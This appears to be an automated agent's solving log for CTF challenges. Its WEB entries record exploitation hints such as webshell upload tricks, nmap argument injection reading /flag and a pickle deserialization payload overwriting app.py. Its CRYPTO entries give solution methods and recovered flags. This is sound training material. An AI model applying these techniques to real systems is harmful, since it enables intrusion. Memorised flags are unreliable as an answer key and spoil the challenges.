WEB | [极客大挑战 2019]Http · WEB | 缺工具:openresty网关强制覆盖所有IP头 前两关Referer+UA已过,第三关only-read-locally试XFF/X-Real-IP | 前两关Referer+UA已过,第三关only-read-locally试XFF/X-Real-IP/Forwarded全No
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | index.php.bak是PHPJiaMi加密,count-1按数字键取jpg而end按插入序取php POST数组upfile[1]=jpg+upfile[0]=php+上传木马写成.php | POST数组upfile[1]=jpg+upfile[0]=php+上传木马写成.php
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | 缺思路:nmap host注入-iL /flag回Host maybe down f6bca显示-oG生效但flag未回显 | f6bca显示-oG生效但flag未回显
WEB | [RCTF 2019]Nextphp · WEB | 缺时间:RCTF Nextphp需putenv+FFI绕disable_functions复杂利用 读库无解法细节 | 读库无解法细节
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战2019 Http,库命中:Referer Sycsecret.buuoj.cn+UA Syclover+XFF本地访问 start报ERR409槽位满active1/limit1被PWN靶机占,按铁律ERR不 | start报ERR409槽位满active1/limit1被PWN靶机占,按铁律ERR不重试
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | 网鼎杯2020朱雀组Nmap,nmap扫描表单host参数flag在/flag,库命中 start报ERR409槽位满active1/limit1被PWN靶机占,按铁律ERR不重试 | start报ERR409槽位满active1/limit1被PWN靶机占,按铁律ERR不重试
WEB | [RCTF 2019]Nextphp · WEB | eval($_GET[a]) RCE,disable_functions禁命令函数,open_basedir限/var/www/html preload.php有Serializable类A,__unserialize触 | preload.php有Serializable类A,__unserialize触发run()->func(arg)任意单参调用
WEB | [极客大挑战 2019]Http · WEB | BUUOJ Http三步头验证,Referer=Sycsecret.buuoj.cn+UA=Syclover已过前两关 第三关only read locally,XFF/X-Real-IP/Client-IP全试无效 | 第三关only read locally,XFF/X-Real-IP/Client-IP全试无效
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战Http,Secret.php需三条件:Referer=Sycsecret.buuoj.cn+UA=Syclover+XFF=12 前两个条件已过,第三条件本地访问被网关剥离XFF | 前两个条件已过,第三条件本地访问被网关剥离XFF
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战Http靶机题env=1 start报ERR409槽位满 | start报ERR409槽位满
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | 网鼎杯Nmap靶机题env=1 start报ERR409槽位满 | start报ERR409槽位满
WEB | [HarekazeCTF2019]Avatar Uploader 1 · W | 靶机题env=1 start ERR409槽位满active1/limit1 | start ERR409槽位满active1/limit1
WEB | [RCTF 2019]Nextphp · WEB | 靶机题env=1 start ERR409槽位满active1/limit1 | start ERR409槽位满active1/limit1
WEB | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]const_pytho | 靶机题env=1 start ERR409槽位满active1/limit1 | start ERR409槽位满active1/limit1
WEB | [CISCN2019 华北赛区 Day1 Web2]ikun · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [HFCTF2021 Quals]Unsetme · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [网鼎杯 2018]Comment · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [GWCTF 2019]我有一个数据库 · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [强网杯 2019]Upload · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [网鼎杯2018]Unfinish · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 2023 公开赛道]medium_sql · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [MRCTF2020]套娃 · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [SCTF2019]Flag Shop · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [BJDCTF2020]The mystery of ip · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [SWPUCTF 2018]SimplePHP · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 2023 公开赛道]POP Gadget · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [GYCTF2020]FlaskApp · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 2023 公开赛道]R!C!E! · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [Dest0g3 520迎新赛]funny_upload · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 公开赛赛道]HTTP · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 公开赛赛道]BabySSTI_Three · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [34C3CTF 2017]urlstorage · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 2023 公开赛道]Include 🍐 · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [CISCN2019 华北赛区 Day1 Web1]Dropbox · WE | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [GXYCTF2019]StrongestMind · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [pasecactf_2019]flask_ssti · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 公开赛赛道]ezAPI · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 公开赛赛道]NotPHP · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [RCTF2015]EasySQL · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [WUSTCTF2020]颜值成绩查询 · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 公开赛赛道]So Baby RCE Again ·  | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 公开赛赛道]又一个SQL · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 公开赛赛道]Word-For-You(2 Gen)  | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [护网杯 2018]easy_laravel · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 公开赛赛道]IncludeTwo · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [BJDCTF2020]EasySearch · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [安洵杯 2019]iamthinking · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | 闯关赛2 · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [CISCN2019 华北赛区 Day1 Web5]CyberPunk ·  | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [CISCN2019 华东南赛区]Double Secret · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [DASCTF X GFCTF 2024｜四月开启第一局]cool_inde | JWT+index类型混淆可拿articles[7]flag,但env=1需靶机 start ERR409槽位满active1/limit1 | start ERR409槽位满active1/limit1
WEB | [CISCN2019 华东南赛区]Web11 · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [b01lers2020]Space Noodles · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NCTF2019]SQLi · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [WUSTCTF2020]CV Maker · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [DASCTF Oct X 吉林工师 欢迎来到魔法世界～]迷路的魔法少女 · | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [Dest0g3 520迎新赛]phpdest · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NewStarCTF 公开赛赛道]Word-For-You · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [GKCTF 2021]easycms · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NPUCTF2020]ezinclude · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [NPUCTF2020]ReadlezPHP · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | EasyBypass · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [2022DASCTF X SU 三月春季挑战赛]ezpop · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | bestphp's revenge · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [DASCTF2024八月开学季！新生逐浪，热血向前]Truman · WE | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [GYCTF2020]Ezsqli · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [WMCTF2020]Make PHP Great Again · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [JMCTF 2021]UploadHub · WEB | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战Http:Referer=Sycsecret.buuoj.cn与UA=Syclover已依次绕过 三层HTTP头套路,第三层XFF本地检查 | 三层HTTP头套路,第三层XFF本地检查
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | 网鼎杯Nmap:host参数拼入nmap命令,注释flag in /flag,结果走result.php?f=md5前5位 库记-iL/命令注入均被过滤,本轮试-oN写web目录/等全失败 | 库记-iL/命令注入均被过滤,本轮试-oN写web目录/等全失败
WEB | [HarekazeCTF2019]Avatar Uploader 1 · W | Harekaze Avatar Uploader1文件上传靶机 需起靶机构造GIF89a图片马绕过getimagesize,剩4分钟需留收尾 | 需起靶机构造GIF89a图片马绕过getimagesize,剩4分钟需留收尾
WEB | [RCTF 2019]Nextphp · WEB | RCTF2019 Nextphp WEB靶机题 需start起靶机+构造PHP反序列化链读flag,剩约3分钟需保收尾 | 需start起靶机+构造PHP反序列化链读flag,剩约3分钟需保收尾
WEB | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]const_pytho | DASCTF2024 const_python WEB靶机 提示src存源码需审计Python应用读/flag,剩3分钟保收尾 | 提示src存源码需审计Python应用读/flag,剩3分钟保收尾
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战Http靶机,Referer=Sycsecret+UA=Syclover过两关 第三关only read locally,XFF/X-Real-IP/Client-IP五变体均不过 | 第三关only read locally,XFF/X-Real-IP/Client-IP五变体均不过
WEB | [极客大挑战 2019]Http · WEB | 三层header:Referer Sycsecret.buuoj.cn+UA Syclover通过,第三层需本地访问 XFF/X-Real-IP等7种变体全被网关覆盖,历史卡openresty | XFF/X-Real-IP等7种变体全被网关覆盖,历史卡openresty
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | 待读 （未记录） | （未记录）
WEB | [HarekazeCTF2019]Avatar Uploader 1 · W | 源码upload.php:finfo判image/png但getimagesize的type非PNG时输出FLAG1 构造PNG魔数+IHDR长度错误(13但只2字节)触发What happened分支 | 构造PNG魔数+IHDR长度错误(13但只2字节)触发What happened分支
WEB | [RCTF 2019]Nextphp · WEB | eval($_GET[a])直注但disable_functions禁system/exec,ffi.enable=preload禁FFI FLAG=not_flag诱饵,open_basedir=/var/www/ht | FLAG=not_flag诱饵,open_basedir=/var/www/html挡读真flag
WEB | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]const_pytho | /src泄露Flask源码,/ppicklee反序列化有黑名单拦os/system但漏subprocess pickle __reduce__用subprocess.Popen将/flag覆盖写入app.py | pickle __reduce__用subprocess.Popen将/flag覆盖写入app.py,再GET /src读回
WEB | [CISCN2019 华北赛区 Day1 Web2]ikun · WEB | CISCN2019 ikun商城,需买LV6但价格高,经典解法购物车整数溢出/负数购买 未完成注册加购溢出JWT伪造全链 | 未完成注册加购溢出JWT伪造全链
WEB | [极客大挑战 2019]Http · WEB | WEB靶机题需start但槽位被占ERR409 平台active_count=1限制,无法访问 | 平台active_count=1限制,无法访问
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | WEB靶机题槽位满ERR409无法start 平台active_count=1限制 | 平台active_count=1限制
WEB | [RCTF 2019]Nextphp · WEB | WEB靶机Nextphp,启动后URL=None无访问地址 平台不给靶机URL,无法交互 | 平台不给靶机URL,无法交互
WEB | [RCTF 2019]Nextphp · WEB | 靶机首页源码是eval($_GET[a])一句话木马,disable_functions禁system/exec/putenv/FFI,op preload.php定义类A,__unserialize有bug(array | preload.php定义类A,__unserialize有bug(array_merge结果丢弃),但$o->unserialize(payload

## CRYPTO (302)
CRYPTO | 显式编码链 · Crypto / Misc | 只含 base64 字母表字符、长度为 4 的倍数、末尾可能有 =；解开一层后仍是同类字符集 把「解出来还是乱码」当成还有下一层的信号，而不是解码失败 | 把「解出来还是乱码」当成还有下一层的信号，而不是解码失败
CRYPTO | RSA 先清点参数，再谈算法 · Crypto/RSA | 题目不给完整的 (n,e,c)，而是给 dp / dq / p+q / (p+1)(q+1) / 残缺的 e dp → 对 k∈[1,e) 试 p=(dp*e-1)/k+1；e=3 且 c<n → 直接整数开方 | dp → 对 k∈[1,e) 试 p=(dp*e-1)/k+1；e=3 且 c<n → 直接整数开方；p+q 与 (p±1)(q±1) → 先还原 n
CRYPTO | 古典密码是「链」，解出一环要问还有没有下一环 · Crypto | Morse 解出来的不是英文而是 666C61677B...（只含 0-9a-f）；base64 解出来是乱码但像 hex 解出只含 0-9a-f → bytes.fromhex；只含 A-Z 且长度是 4 的倍数 →  | 解出只含 0-9a-f → bytes.fromhex；只含 A-Z 且长度是 4 的倍数 → base64；只有 0/1 → 二进制转 ASCII
CRYPTO | IC 判单表还是多表，但短文本别信 IC · Crypto | 一串纯字母，不确定是替换还是 Vigenere ic > 0.060 → 单表；< 0.045 → 多表（先猜 key 长再逐列频率）；介于之间且 | ic > 0.060 → 单表；< 0.045 → 多表（先猜 key 长再逐列频率）；介于之间且 n<120 → IC 方差太大，直接两种都试
CRYPTO | 单表替换的自动求解有长度下限 · Crypto | 题名带「替换」「换位」，字母频率接近英文，但只有几十个字符 >150 字符用 subst（退火 + bigram/trigram + 常用词）能到 90%+；< | >150 字符用 subst（退火 + bigram/trigram + 常用词）能到 90%+；<80 字符直接按 the/and 词形人工推
CRYPTO | 残缺 MD5：爆破的是明文，不是 hash · Crypto | 题面给「残缺的 MD5」（中间几位看不见）+「明文里有 N 位未知字符」 md5(候选) 与掩码逐位比较，? 位跳过；26³=17576 次秒出 | md5(候选) 与掩码逐位比较，? 位跳过；26³=17576 次秒出
CRYPTO | 两段等长十六进制串 = 异或 · Crypto | 题目给「密文」和「key」两段长度相同的 hex 串，或题名暗示「相吸/相斥」 bytes(x^y for x,y in zip(ct,key))，一步出明文 | bytes(x^y for x,y in zip(ct,key))，一步出明文
CRYPTO | 凯撒？替换？呵呵! · CRYPTO | 密文MTHJ{}前4字母非凯撒可映射flag 单表替换，quipqiup思路破解出明文 | 单表替换，quipqiup思路破解出明文
CRYPTO | 凯撒？替换？呵呵! · CRYPTO | rar有密+头损坏，key.ftm实为FAT32内嵌key.pcap USB鼠标流量 猪圈密码，flag=whenthepigwanttoeat | 猪圈密码，flag=whenthepigwanttoeat
CRYPTO | 一张谍报 · CRYPTO | doc双段落diff得黑话替换表，翻译行话情报 南天菩萨放鹰捉猴头 | 南天菩萨放鹰捉猴头
CRYPTO | 鸡藕椒盐味 · CRYPTO | 鸡藕椒盐=奇偶校验，海明码12位反转后纠错第9位 110110100000的md5 | 110110100000的md5
CRYPTO | [NCTF2019]Keyboard · CRYPTO | 密文全是键盘第一行字母qwertyuiop，按九键T9解码 youaresosmart... | youaresosmart...
CRYPTO | [MRCTF2020]古典密码知多少 · CRYPTO | 蓝=猪圈 橙=圣堂武士 黑=标准银河字母，得FGCPFLIRTUASYON 栅栏3栏=FLAGISCRYPTOFUN | 栅栏3栏=FLAGISCRYPTOFUN
CRYPTO | [BJDCTF 2nd]老文盲了 · CRYPTO | 生僻字转拼音谐音:bjd大括号这就是flag直接交了吧大括号 括号内生僻字原样提交 | 括号内生僻字原样提交
CRYPTO | [BJDCTF 2nd]Y1nglish-y1ng · CRYPTO | 长英文单表替换，crypto_chain.py subst 一击命中 quipquip/Brut3_f0rc3 按可读性修正 | quipquip/Brut3_f0rc3 按可读性修正
CRYPTO | [BJDCTF2020]RSA · CRYPTO | pow(294,e,n)爆破得e=52361；已知明文BJD*32差值与n1求gcd得q BJD{p_is_common_divisor} | BJD{p_is_common_divisor}
CRYPTO | [AFCTF2018]你能看出这是什么加密么 · CRYPTO | p q e c 全给，标准RSA解密+PKCS1去填充 R54_ | R54_
CRYPTO | rsa2 · CRYPTO | e超大→Wiener连分数攻击得d，md5(hex(d)) 8159e6c4... | 8159e6c4...
CRYPTO | rsa2 · CRYPTO | e巨大→Wiener连分数求小d md5(hex(d)+L)模拟py2长整型L后缀 | md5(hex(d)+L)模拟py2长整型L后缀
CRYPTO | [NCTF2019]babyRSA · CRYPTO | q=nextPrime(p)相邻素数，ed-1=k*phi，遍历k与delta解二次方程还原p gOO0000000d | gOO0000000d
CRYPTO | [ACTF新生赛2020]crypto-rsa0 · CRYPTO | tar套zip伪加密(标志位0x0009)，清GP bit后解压得p,q明文 n0w_y0u_see_RSA | n0w_y0u_see_RSA
CRYPTO | [BJDCTF 2nd]cat_flag · CRYPTO | gif网格8x10只猫，鸡腿=1饭团=0，参照块MSE分类得80bit BJD{M!a0~} | BJD{M!a0~}
CRYPTO | [ACTF新生赛2020]crypto-rsa3 · CRYPTO | q=next_prime(p)相邻素数，Fermat分解秒破 p_and_q_should_not_be_so_close_in_value | p_and_q_should_not_be_so_close_in_value
CRYPTO | [BJDCTF2020]rsa_output · CRYPTO | 同n不同e两密文，扩展欧几里得共模攻击 r3a_C0mmoN_moD@_4ttack | r3a_C0mmoN_moD@_4ttack
CRYPTO | 这是什么 · CRYPTO | 假apk实为doc，WordDocument流utf-16字节交换出JSFuck，node执行得flag a0448fd7... | a0448fd7...
CRYPTO | [MRCTF2020]天干地支+甲子 · CRYPTO | 干支序号(甲子=1)+60为甲子→ASCII Goodjob | Goodjob
CRYPTO | [MRCTF2020]vigenere · CRYPTO | IC定keylen=6，卡方逐列破出key=gsfepn，明文是网络独立宣言 vigenere_crypto_crack_man | vigenere_crypto_crack_man
CRYPTO | [RoarCTF2019]babyRSA · CRYPTO | p=nextPrime((A-d)!%A)，威尔逊定理逆元求阶乘模 r=n/pq 威尔逊定理是题眼 | r=n/pq 威尔逊定理是题眼
CRYPTO | 四面八方 · CRYPTO | key1/key2 四方密码解出乱串 ypqcgaodrtccesnkqa 字母重排得 youngandsuccessful | 字母重排得 youngandsuccessful
CRYPTO | [HDCTF2019]together · CRYPTO | pubkey1/2 模数相同 e=2333/23333 扩展欧几里得共模攻击直接得明文 | 扩展欧几里得共模攻击直接得明文
CRYPTO | [BJDCTF2020]编码与调制 · CRYPTO | hex串+曼彻斯特提示图 10→1,01→0解出BJD{DifManchestercode} | 10→1,01→0解出BJD{DifManchestercode}
CRYPTO | [BJDCTF2020]编码与调制 · CRYPTO | 整篇Vigenère英文+key被吃 卡方法解出key=csuwangjiang 明文独立宣言 | 卡方法解出key=csuwangjiang 明文独立宣言
CRYPTO | [AFCTF2018]Vigenère · CRYPTO | 同题换fid复现 直接交flag{Whooooooo_U_Gotcha!} | 直接交flag{Whooooooo_U_Gotcha!}
CRYPTO | [网鼎杯 2020 青龙组]you_raise_me_up · CRYPTO | c=m^x mod2^512 群2^510循环,逐位Pohlig-Hellman求2-adic离散对数 | 群2^510循环,逐位Pohlig-Hellman求2-adic离散对数
CRYPTO | [MRCTF2020]keyboard · CRYPTO | keyboard.txt 里11组纯数字重复串 题名keyboard即T9九宫格:数字定键重复次数定第几个字母,得mobilephone包flag{ | 题名keyboard即T9九宫格:数字定键重复次数定第几个字母,得mobilephone包flag{}
CRYPTO | [WUSTCTF2020]佛说：只能四天 · CRYPTO | 佛曰经文361字,描述旧约新约,hint说凯撒不是最后一步 与佛论禅(加佛曰:前缀)→核心价值观→栅栏两次→凯撒位移3→base32得ni_hao_xiang_ | 与佛论禅(加佛曰:前缀)→核心价值观→栅栏两次→凯撒位移3→base32得ni_hao_xiang_xiang_da_wo包flag{}
CRYPTO | [SUCTF2019]MT · CRYPTO | mt.py里convert是MT19937的tempering四次异或位移,给了transformed_flag的hex 对3个4字节块逆tempering(右19/左17/左9/右13)还原字节再hex拼flag{} | 对3个4字节块逆tempering(右19/左17/左9/右13)还原字节再hex拼flag{}
CRYPTO | [NPUCTF2020]这是什么觅🐎 · CRYPTO | zip内flag.jpg日历图,圈2-8,纸条F1W1S22... 星期首字母+行号查日历得3,1,12,5,14,4,1,18转字母=calendar | 星期首字母+行号查日历得3,1,12,5,14,4,1,18转字母=calendar
CRYPTO | [WUSTCTF2020]B@se · CRYPTO | 自定义base64表,处缺4字符 找出标准表缺失的ju34,24种排列穷举解码,唯一全可读者即答案 | 找出标准表缺失的ju34,24种排列穷举解码,唯一全可读者即答案
CRYPTO | [INSHack2017]rsa16m · CRYPTO | 7MB文件含16.7M位n,14M位c,e=0x10001 c正好是m^65537未取模,直接iroot开方得INSA{...} | c正好是m^65537未取模,直接iroot开方得INSA{...}
CRYPTO | [BJDCTF2020]Polybius · CRYPTO | 密文28字符全由元音aeiou组成,明文长14 穷举元音到12345的120种映射+标准方阵解码,出flagispolybius | 穷举元音到12345的120种映射+标准方阵解码,出flagispolybius
CRYPTO | [AFCTF2018]可怜的RSA · CRYPTO | 公钥2070位n含小因子3133337,sympy直接拆出 求d后须用PKCS1_OAEP解密而非裸pow | 求d后须用PKCS1_OAEP解密而非裸pow
CRYPTO | [AFCTF2018]BASE · CRYPTO | 队列重复项，同一题已在 PCHAL-2026-5289 解出 平台 ALREADY_SOLVED | 平台 ALREADY_SOLVED
CRYPTO | [AFCTF2018]Single · CRYPTO | 重复队列项，同题刚 skip 同 cid 1cb2e151 | 同 cid 1cb2e151
CRYPTO | [UTCTF2020]OTP · CRYPTO | 附件直接给了 A XOR A 结果 hex hex 转字符即 utflag{tw0_tim3_p4ds} | hex 转字符即 utflag{tw0_tim3_p4ds}
CRYPTO | [NewStarCTF 2023 公开赛道]brainfuck · CRYP | 附件是纯brainfuck代码 手写解释器直接跑出flag | 手写解释器直接跑出flag
CRYPTO | [watevrCTF 2019]ECC-RSA · CRYPTO | P521曲线RSA:p/q为sG的x/y坐标 q^2=p^3-3p+b mod M代n/p得五次方程,sympy GF分解取根 | q^2=p^3-3p+b mod M代n/p得五次方程,sympy GF分解取根
CRYPTO | [GUET-CTF2019]Uncle Sam · CRYPTO | n=p^2q 3071bit, e=n 的 Rabin 变体 小因子试除无果, 需 p 泄漏或 rho 强算 | 小因子试除无果, 需 p 泄漏或 rho 强算
CRYPTO | [网鼎杯 2020 青龙组]boom · CRYPTO | PE32 exe；strings 见 md5:46e5... 三关提示与 flag{%s_%d%d%d_%lld} writeup: en5oy+三元方程74/68/31+x(x+1)=794372221893628 | writeup: en5oy+三元方程74/68/31+x(x+1)=7943722218936282→89127561，本地验算全True
CRYPTO | [RoarCTF2019]RSA · CRYPTO | 题面A=B^2019+y^316+(y+1)/x，p=next_prime(z*x*y),q=next_prime(z)，620字符文本 枚举小整数命中x=2,y=83,B=1还原A；q≈isqrt(n/xy)附近枚举素 | 枚举小整数命中x=2,y=83,B=1还原A；q≈isqrt(n/xy)附近枚举素数分解n，65537解密得RoarCTF{...}
CRYPTO | [GUET-CTF2019]NO SOS · CRYPTO | 49个Unicode符号.-–…—，题名NO SOS提示不是摩斯 映射.→0 -→1 …→000 –→11 —→111拼65位；5位一组培根解码得flagisguet | 映射.→0 -→1 …→000 –→11 —→111拼65位；5位一组培根解码得flagisguetkkp
CRYPTO | [NewStarCTF 2023 公开赛道]滴啤 · CRYPTO | py给n、d%(p-1)=dp、c，e=65537；题面「不分解也能求」「滴啤」=dp rsa_extra.py --dp 直接dp攻击成功k=1757，出flag{cd5ff82d-.. | rsa_extra.py --dp 直接dp攻击成功k=1757，出flag{cd5ff82d-...}
CRYPTO | [AFCTF2018]MyOwnCBC · CRYPTO | MyOwnCBC.py把上一块密文当AES-256密钥(非标准CBC)，cipher=53个32字节块 从i=1起Pi=AES_ECB_dec(C(i-1),Ci)直解；尾部得afctf{Don't_be | 从i=1起Pi=AES_ECB_dec(C(i-1),Ci)直解；尾部得afctf{Don't_be_fooled_by_yourself}去前缀包f
CRYPTO | [BSidesSF2020]decrypto-2 · CRYPTO | SVG固定头可做已知明文 用sha256链K_{n+1}=sha256(K_n+pack(n+1))续推全流 | 用sha256链K_{n+1}=sha256(K_n+pack(n+1))续推全流
CRYPTO | [AFCTF2018]一道有趣的题目 · CRYPTO | 变步长异或,space随明文奇偶±1 手推/simple模拟unsat,z3精确分支语义+afctf{前缀约束即解 | 手推/simple模拟unsat,z3精确分支语义+afctf{前缀约束即解
CRYPTO | [AFCTF2018]Tiny LFSR · CRYPTO | 有明文对Plain.txt+cipher.txt可求104字节密钥流 已知流反解LFSR64位状态(z3按mask抽bit)再生成全流 | 已知流反解LFSR64位状态(z3按mask抽bit)再生成全流
CRYPTO | [NewStarCTF 2023 公开赛道]babyencoding · C | 三段分别 base64/base32/uuencode 第三段反引号当0、'='为uu长度位 | 第三段反引号当0、'='为uu长度位
CRYPTO | [UTCTF2020]basic-crypto · CRYPTO | 二进制空格+base64+单表替换三层 subst脚本跑通得明文UTFLAG | subst脚本跑通得明文UTFLAG
CRYPTO | [NCTF2019]Reverse · CRYPTO | K10泄露8位未知256候选全试;K10竟对应pyDes第16轮;逆推后无候选能解出NCTF{,疑pyDes版本差异 （未记录） | （未记录）
CRYPTO | [GKCTF2020]babycrypto · CRYPTO | n/e/enc+p>>128<<128(p高896位已知) 手写Coppersmith:sympy LLL构格+多项式GCD求根恢复p低128位 | 手写Coppersmith:sympy LLL构格+多项式GCD求根恢复p低128位
CRYPTO | [De1CTF2019]xorz · CRYPTO | 源码c=p^key[i%k]^salt[i%14],salt=WeAreDe1taTeam,key=flag内容 逐字节消salt后枚举k按列英文频率加权爆破,IC最高k=30还原十四行诗得key | 逐字节消salt后枚举k按列英文频率加权爆破,IC最高k=30还原十四行诗得key
CRYPTO | [NPUCTF2020]EzRSA · CRYPTO | n+gift=lcm(p-1,q-1)+e=54722+c t=e/2与gift互质,d为t模gift逆元,c^d=m^2开方得m | t=e/2与gift互质,d为t模gift逆元,c^d=m^2开方得m
CRYPTO | [ACTF新生赛2020]crypto-classic1 · CRYPTO | tar含hint键盘串+vigenere.zip密文SRLU{...} 键盘围栏得circle解zip,密钥SP按全字符位置推进解维吉尼亚 | 键盘围栏得circle解zip,密钥SP按全字符位置推进解维吉尼亚
CRYPTO | LeftOrRight · CRYPTO | 结构已看清:左右各32个0x??为同字符集两排列+中间864x540牛图 缺思路:32字符置换还原规则未定 | 缺思路:32字符置换还原规则未定
CRYPTO | [AFCTF2018]One Secret, Two encryption  | 两公钥n不同+两密文;题面素数偷懒暗示共享素数 gcd(n1,n2)得1024bit共享p,构造私钥PKCS1_v1_5解密得afctf{...}换 | gcd(n1,n2)得1024bit共享p,构造私钥PKCS1_v1_5解密得afctf{...}换flag{}前缀
CRYPTO | [BSidesSF2019]slashslash · CRYPTO | zip注释SevenPinLock0123456,内为Salted__开头openssl enc密文 以注释串作密码,-md md5解AES-128-CBC得CTF{always_add_comment | 以注释串作密码,-md md5解AES-128-CBC得CTF{always_add_comments}
CRYPTO | [BJDCTF2020]伏羲六十四卦 · CRYPTO | 64卦名+b=7,附仿射a*(x-97)+b与位移-5-i脚本 伏羲先天卦序转索引再两层base64,逆位移并爆破a=11得明文串 | 伏羲先天卦序转索引再两层base64,逆位移并爆破a=11得明文串
CRYPTO | [XNUCA2018]baby_crypto · CRYPTO | 周期仿射c=p*a[i%m]+k[i%n]mod26,英文长文28628字符,末尾flagis IC定周期L=6,逐列英文频率卡方爆破(a,k)解密得末尾flagishelloxnucagoodl | IC定周期L=6,逐列英文频率卡方爆破(a,k)解密得末尾flagishelloxnucagoodluck
CRYPTO | [ACTF新生赛2020]crypto-aes · CRYPTO | output首行32字节整数+16字节密文,AES-CBC key=2字节重复16次,取key^整数低16字节即iv,枚举65536 | key=2字节重复16次,取key^整数低16字节即iv,枚举65536
CRYPTO | HAVE_FUN · CRYPTO | e=103629 与phi不互素(gcd=3) 用e/3求d,再对结果开三次整数根,恰好精确 | 用e/3求d,再对结果开三次整数根,恰好精确
CRYPTO | [AFCTF2018]花开藏宝地 · CRYPTO | 5份秘密共享(阈值3): s1生日zip=19260817、s2小写口令=alice、s4伪加密已解出x1/x2/x4 拿到3份但插值f(0)非文本,疑需第4份/多项式deg3,且secret3/5口令未破 | 拿到3份但插值f(0)非文本,疑需第4份/多项式deg3,且secret3/5口令未破
CRYPTO | [WUSTCTF2020]大数计算 · CRYPTO | 题面拆4段: 阶乘/幂和/42的a^3+b^3+c^3/图片积分式 放开sys.set_int_max_str_digits后取前8位转hex; Part4见jpg: | 放开sys.set_int_max_str_digits后取前8位转hex; Part4见jpg: ∫0..22 2x dx+36=520 ×1314
CRYPTO | [QCTF2018]Xman-RSA · CRYPTO | 脚本是替换密码的py2源码，推出映射还原逻辑 共模攻击恢复n1→gcd(n1,n2)分解→两段解密交错 | 共模攻击恢复n1→gcd(n1,n2)分解→两段解密交错
CRYPTO | [NPUCTF2020]Classical Cipher · CRYPTO | key.txt是Atbash:the_key_is_atbash解压 图=猪圈密码+埃及象形文字对照表 | 图=猪圈密码+埃及象形文字对照表
